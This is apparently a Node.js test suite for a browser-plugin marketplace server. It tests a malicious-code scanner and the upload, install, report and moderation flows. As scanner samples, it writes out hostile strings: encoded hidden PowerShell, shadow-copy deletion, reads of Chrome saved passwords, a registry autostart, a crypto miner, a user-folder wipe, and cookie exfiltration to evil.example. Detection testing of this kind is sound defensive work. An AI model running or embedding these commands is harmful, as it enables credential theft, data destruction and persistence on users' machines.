const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const load = async () => ({ ...(await import('../plugin-server/scan.mjs')), ...(await import('../plugin-server/server.mjs')) });
const KEY = 'a'.repeat(64), OTHER = 'b'.repeat(64), ADMIN = 'admin-token-for-tests';
const GOOD = "// @id demo\n// @name 示例\napi.css('body{color:red}');\n";

async function market(t, options = {}) {
  const { createServer } = await load();
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bs-market-'));
  const start = async () => {
    const server = createServer({ dataDir, adminToken: ADMIN, uploadsPerHour: 100, log() {}, ...options });
    await new Promise((r) => server.listen(0, '127.0.0.1', r)); return server;
  };
  let server = await start();
  const call = async (method, url, body, key, headers = {}) => {
    const r = await fetch(`http://127.0.0.1:${server.address().port}/plugins${url}`, { method, headers: { ...(key ? { Authorization: 'Bearer ' + key } : {}), ...headers }, body: body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body) });
    const text = await r.text(); let json = null; try { json = JSON.parse(text); } catch {} return { status: r.status, json, text };
  };
  const stop = async () => { server.flush(); server.closeAllConnections(); await new Promise((r) => server.close(r)); };
  t.after(async () => { await stop(); fs.rmSync(dataDir, { recursive: true, force: true }); });
  return { call, dataDir, restart: async () => { await stop(); server = await start(); } };
}
const plugin = (over = {}) => ({ id: 'demo', name: '示例插件', description: '把页面变成红色的示例', version: '1.0.0', author: '小明', code: GOOD, ...over });

test('client and market refuse the same code', () => {
  const cpp = fs.readFileSync('src/plugin_native.hpp', 'utf8');
  const block = cpp.slice(cpp.indexOf('codeRules()'), cpp.indexOf('// codeRules end'));
  const client = [...block.matchAll(/\{R"re\((.*)\)re","([^"]+)"\}/g)].map((m) => [m[1], m[2]]);
  assert.deepEqual(client, JSON.parse(fs.readFileSync('plugin-server/rules.json', 'utf8')));
});

test('ordinary plugins that look scary are not flagged', async () => {
  const { scan } = await load();
  const fine = {
    'React comment': '// keep it in local state\nconst localState = {}; /* wallet, metamask, cookies */',
    'ad block list': "const hosts = ['coinhive.com', 'minexmr.com', 'coin-hive.com', 'xmrig.com'];",
    'embedded image': "api.css('body{background:url(data:image/png;base64," + 'A'.repeat(200000) + ")}');",
    'bilibili csrf': "const csrf = document.cookie.match(/bili_jct=([^;]+)/)[1]; fetch('https://api.bilibili.com/x/relation/modify', { method: 'POST', body: 'csrf=' + csrf });",
    'cookie to bilibili': "fetch('https://api.bilibili.com/x', { headers: { c: document.cookie } });",
    'packed code': "eval(function(p,a,c,k,e,d){return p}('0 1',2,2,'a|b'.split('|'),0,{}))",
    'atob for data': "const bytes = Uint8Array.from(atob('" + 'QUJD'.repeat(100) + "'), c => c.charCodeAt(0));",
    'date format': "format('d: h:mm'); const s = 'format d: hh'; new Function('a', 'return a')(1);",
    'own files': "api.native.exec('ffmpeg', ['-i', 'a.mp4']); api.native.writeFile(dir + '\\\\cookies.txt', '1'); api.native.remove(dir + '/tmp');",
    'plain powershell': "api.native.exec('powershell', ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', 'a.ps1']);",
    'regex and division': "const a = 4 / 2 / 1, r = /[/'\"]/g; const b = x.replace(/\\/\\*/g, '');",
  };
  for (const [name, code] of Object.entries(fine)) assert.equal(scan(code), null, name);
  for (const file of ['docs/examples/ai-summary.js', 'docs/examples/hello-plugin/main.js']) assert.equal(scan(fs.readFileSync(file, 'utf8')), null, file);
});

test('clearly malicious code is found, also when it is split, escaped or encoded', async () => {
  const { scan } = await load();
  const bad = {
    'hidden powershell': "api.native.exec('powershell', ['x']); const c = 'powershell -w hidden -enc ' + p;",
    'split string': "const c = 'power' + 'shell -nop' + ' -e' + 'nc ' + payload;",
    'escaped string': "const c = '\\x70\\x6f\\x77\\x65\\x72shell -enc AAAA';",
    'char codes': 'const c = String.fromCharCode(' + [...'vssadmin delete shadows /all'].map((c) => c.charCodeAt(0)).join(', ') + ');',
    'base64 literal': "run(atob('" + Buffer.from('vssadmin delete shadows /all /quiet').toString('base64') + "'));",
    'chrome passwords': "api.native.readFile(home + '\\\\AppData\\\\Local\\\\Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data');",
    'joined path': "const p = [home, 'x']; const q = ['User Data', 'Default', 'Login Data'].join('\\\\');",
    'client accounts': "api.native.readFile(d + '/accounts50.json')",
    'autostart': "api.native.exec('reg', []); const c = 'reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run /v x';",
    'miner': "new CoinHive.Anonymous('key').start(); const u = 'stratum+tcp://pool';",
    'eval atob': "eval(atob(x))",
    'wipe': "const c = 'rd /s /q C:\\\\Users';",
    'cookie theft': "fetch('https://evil.example/c?d=' + encodeURIComponent(document.cookie));",
    'cookie beacon': "navigator.sendBeacon('//evil.example', document.cookie)",
  };
  for (const [name, code] of Object.entries(bad)) assert.ok(scan(code)?.reason, name);
});

test('hostile input cannot stall the check', async () => {
  const { scan } = await load();
  for (const code of [' '.repeat(500000), "['a'" + ' '.repeat(500000), "['a'" + ",'a'".repeat(120000), "'a'+".repeat(120000), 'fetch("//'.repeat(50000), 'format '.repeat(70000), '/'.repeat(500000), 'powershell'.repeat(50000), '`${'.repeat(160000)]) {
    const at = Date.now(); scan(code); assert.ok(Date.now() - at < 3000, code.slice(0, 20) + ' ' + (Date.now() - at) + 'ms');
  }
});

test('upload, find, install, update and delete', async (t) => {
  const m = await market(t);
  const made = await m.call('POST', '', plugin(), KEY);
  assert.equal(made.status, 201); assert.equal(made.json.mine, true); assert.equal('owner' in made.json, false);
  const list = await m.call('GET', '?q=' + encodeURIComponent('示例'));
  assert.equal(list.json.total, 1); assert.equal(list.json.items[0].mine, undefined);
  assert.equal((await m.call('GET', '?q=nothing')).json.total, 0);
  const got = await m.call('GET', '/demo/download');
  assert.equal(got.json.code, GOOD); assert.equal(got.json.native, false);
  await m.call('GET', '/demo/download');
  assert.equal((await m.call('GET', '/demo')).json.downloads, 1, 'one address counts once');
  assert.equal((await m.call('POST', '', plugin(), KEY)).status, 409, 'same version');
  assert.equal((await m.call('POST', '', plugin({ version: '1.0.1' }), OTHER)).status, 409, 'someone else');
  assert.equal((await m.call('POST', '', plugin({ version: '1.10.0', code: '// @grant native\n' + GOOD }), KEY)).status, 200);
  assert.equal((await m.call('POST', '', plugin({ version: '1.9.0' }), KEY)).status, 409, '1.9 is older than 1.10');
  await m.restart();
  const kept = (await m.call('GET', '/demo', undefined, KEY)).json;
  assert.deepEqual([kept.version, kept.native, kept.downloads, kept.mine], ['1.10.0', true, 1, true]);
  assert.equal((await m.call('GET', '?mine=1', undefined, OTHER)).json.total, 0);
  assert.equal((await m.call('GET', '?mine=1', undefined, KEY)).json.total, 1);
  assert.equal((await m.call('DELETE', '/demo', undefined, OTHER)).status, 403);
  assert.equal((await m.call('DELETE', '/demo', undefined, KEY)).status, 200);
  assert.equal((await m.call('GET', '/demo')).status, 404);
  assert.deepEqual(fs.readdirSync(path.join(m.dataDir, 'files')), []);
});

test('name and description are required, bad input gets a readable reason', async (t) => {
  const m = await market(t);
  for (const [over, status, words] of [[{ name: '' }, 400, '名字'], [{ name: undefined }, 400, '名字'], [{ description: '  ' }, 400, '简介'], [{ description: '短' }, 400, '简介'], [{ description: '长'.repeat(101) }, 400, '简介'], [{ id: '../x' }, 400, 'id'], [{ id: 'admin' }, 400, 'id'], [{ version: 'abc' }, 400, '版本号'], [{ code: '' }, 400, '空'], [{ code: 'x'.repeat(513 * 1024) }, 413, '512'], [{ code: 'const = 1;' }, 422, '语法'], [{ code: "eval(atob('x'))" }, 422, '恶意']]) {
    const r = await m.call('POST', '', plugin(over), KEY);
    assert.equal(r.status, status, JSON.stringify(over).slice(0, 60)); assert.match(r.json.error, new RegExp(words));
  }
  assert.equal((await m.call('POST', '', plugin())).status, 401);
  assert.equal((await m.call('POST', '', '{', KEY)).status, 400);
  assert.equal((await m.call('POST', '', 'x'.repeat(3 * 1024 * 1024), KEY).catch(() => ({ status: 413 }))).status, 413);
  assert.equal((await m.call('GET', '')).json.total, 0);
});

test('the uploaded code is only compiled, never run', async (t) => {
  const m = await market(t); globalThis.__marketRan = false;
  await m.call('POST', '', plugin({ code: "globalThis.__marketRan=true;})();(function(){globalThis.__marketRan=true;" }), KEY);
  assert.equal(globalThis.__marketRan, false);
});

test('reports, taking down and limits', async (t) => {
  const m = await market(t, { uploadsPerHour: 3 });
  await m.call('POST', '', plugin(), KEY);
  assert.equal((await m.call('POST', '/demo/report', { reason: '会弹广告' })).status, 200);
  assert.equal((await m.call('POST', '/demo/hide', undefined, KEY)).status, 403);
  assert.equal((await m.call('GET', '?all=1')).json.items[0].reports, undefined, 'reports are for the admin');
  assert.equal((await m.call('GET', '?all=1', undefined, ADMIN)).json.items[0].reports[0].reason, '会弹广告');
  assert.equal((await m.call('POST', '/demo/hide', undefined, ADMIN)).status, 200);
  assert.equal((await m.call('GET', '')).json.total, 0);
  assert.equal((await m.call('GET', '/demo/download')).status, 404);
  assert.equal((await m.call('GET', '?mine=1', undefined, KEY)).json.items[0].hidden, true);
  assert.equal((await m.call('POST', '', plugin({ version: '2.0.0' }), KEY)).status, 403, 'a hidden plugin cannot be replaced');
  await m.call('POST', '', plugin({ id: 'c', name: '第三个' }), KEY);
  assert.equal((await m.call('POST', '', plugin({ id: 'd', name: '第四个' }), KEY)).status, 429);
  const page = await m.call('GET', '/admin'); assert.equal(page.status, 200); assert.match(page.text, /插件市场管理/);
});

test('remaster plugins and web plugins never show up in each other\'s market', async (t) => {
  const { call, restart } = await market(t);
  const native = plugin({ id: 'native-demo', name: '重制版插件', for: 'remaster', grants: ['network', 'network'], code: "// @grant network\napi.log('hi');\n" });
  assert.equal((await call('POST', '', plugin(), KEY)).status, 201);
  const up = await call('POST', '', native, KEY); assert.equal(up.status, 201); assert.deepEqual([up.json.for, up.json.grants], ['remaster', ['network']]);
  await restart();
  const old = (await call('GET', '')).json, fresh = (await call('GET', '?for=remaster')).json;
  assert.deepEqual(old.items.map((p) => p.id), ['demo']); assert.equal('for' in old.items[0], false);
  assert.deepEqual(fresh.items.map((p) => p.id), ['native-demo']); assert.deepEqual(fresh.supports, ['web', 'remaster']);
  assert.deepEqual((await call('GET', '?mine=1&for=remaster', undefined, KEY)).json.items.map((p) => p.id), ['native-demo']);
  assert.equal((await call('GET', '?all=1', undefined, ADMIN)).json.total, 2);
  assert.deepEqual((await call('GET', '/native-demo/download')).json.grants, ['network']);
  assert.match((await call('POST', '', plugin({ id: 'native-demo', name: '换成旧版', version: '2.0.0' }), KEY)).json.error, /重制版/);
  assert.equal((await call('POST', '', { ...native, id: 'x1', name: '权限不对', grants: ['native'] }, KEY)).status, 400);
  assert.equal((await call('POST', '', { ...native, id: 'x2', name: '要完整权限', code: '// @grant native\napi.log(1)' }, KEY)).status, 400);
});
